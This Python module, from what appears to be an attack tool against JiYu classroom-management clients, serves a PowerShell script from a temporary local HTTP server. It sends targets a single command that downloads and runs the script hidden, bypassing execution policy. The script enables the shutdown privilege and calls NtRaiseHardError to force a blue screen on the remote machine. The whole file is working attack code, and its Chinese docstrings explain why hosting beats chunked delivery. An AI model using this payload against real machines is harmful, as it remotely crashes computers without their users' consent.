"""蓝屏载荷：把脚本挂在本机临时 HTTP 服务上，由目标自己取回执行。

脚本有三百多个字符，超过命令通道单条 163 个 UTF-16 单元的上限。早先按 base64
分片写临时文件要连发六七条报文，目标侧常常只执行其中几条，落地的文件不全就解
不出脚本；改成托管后只发一条命令，与反弹终端下发脚本的做法一致。

流程：挑目标能回连的本机地址 → 起一个随机端口的临时 HTTP 服务，只回同一份
脚本 → 下发一条「下载并立即执行」的 PowerShell 命令 → 目标取回后脚本自己启用
关机特权并调用 NtRaiseHardError。
"""

import secrets
from threading import Lock

from NeoJiYuTrainer.Packets.Codec import pkg_sendlist
from NeoJiYuTrainer.Packets.Constants import (
    BLUE_SCREEN_SCRIPT,
    BLUE_SCREEN_SERVE_SECONDS,
    BLUE_SCREEN_WAIT_SECONDS,
)
from NeoJiYuTrainer.Shared.HttpServer import ScriptHttpServer
from NeoJiYuTrainer.System.Net.Local import detect_local_ip

# 当前托管的服务：同一目标网段复用；不同网段或排队中的任务各自保留到 TTL，
# 避免新服务启动时把上一批目标还没取走的脚本关掉。
_servers = []
_server_lock = Lock()


class BlueScreenServer(ScriptHttpServer):
    """临时托管的 HTTP 服务：任何路径都回同一份脚本，取走后等超时自关。"""

    def __init__(self, host):
        """初始化服务。

        Args:
            host: 目标回连用的本机 IPv4 地址，监听端口由系统分配。
        """
        # 路径里带随机令牌，局域网内只有拿到命令的目标才能下载脚本。
        path = "/bs-%s.ps1" % secrets.token_urlsafe(8)
        super().__init__(host, BLUE_SCREEN_SCRIPT, path, BLUE_SCREEN_SERVE_SECONDS)

    @property
    def url(self):
        """返回目标下载脚本用的地址，未启动时端口为 0。"""
        return self.url_for()

    def wait(self, timeout=BLUE_SCREEN_WAIT_SECONDS, expected=1):
        """等目标把脚本取走。"""
        return super().wait(timeout, expected)


def _running_server(target=None):
    """返回正在托管的服务，没有就新建一个。

    Args:
        target: 目标地址，用来挑目标回连得到的本机网卡。

    Returns:
        BlueScreenServer: 已启动的服务。
    """
    host = detect_local_ip(target)
    with _server_lock:
        _servers[:] = [item for item in _servers if not item.closed]
        for item in _servers:
            if item.host == host:
                return item
        server = BlueScreenServer(host)
        server.start()
        _servers.append(server)
        return server


def blue_screen_command(target=None):
    """返回下发给目标的那条命令：取回脚本并立即执行。

    Args:
        target: 目标地址，用来挑目标能回连的本机地址；省略时按通用网卡探测。

    Returns:
        str: 一条可以直接走远程命令通道的命令。
    """
    url = _running_server(target).url
    return (
        "powershell -w hidden -ExecutionPolicy Bypass -c "
        "\"IEX((New-Object Net.WebClient).DownloadString('%s'))\"" % url
    )


def blue_screen_packets(target=None):
    """返回蓝屏所需的报文：一条取回脚本的命令。

    Args:
        target: 目标地址，用来挑目标能回连的本机地址；省略时按通用网卡探测。

    Returns:
        list[list[int]]: 待发送的命令报文。
    """
    return [pkg_sendlist("-c", blue_screen_command(target))]


def payload_hint():
    """返回载荷说明的中文提示，供 DEBUG 日志使用。

    目标只需普通用户令牌即可执行：关机特权在工作站默认授予 Users，脚本自行
    启用后调用内核接口，不建计划任务，也不需要管理员。

    Returns:
        str: 形如「脚本由本机临时 HTTP 托管…；报文 1 条」。
    """
    return (
        "脚本由本机临时 HTTP 托管，目标取回后启用关机特权并调用 "
        "NtRaiseHardError；报文 1 条"
    )


def wait_for_blue_screen(timeout=BLUE_SCREEN_WAIT_SECONDS, expected=1):
    """等目标取回脚本，供发完就退出的命令行使用。

    Args:
        timeout: 最长等待秒数。
        expected: 需要取回脚本的不同目标数量。

    Returns:
        bool: 目标已取回脚本时为 True。
    """
    with _server_lock:
        server = next((item for item in reversed(_servers) if not item.closed), None)
    return server is not None and server.wait(timeout, expected)
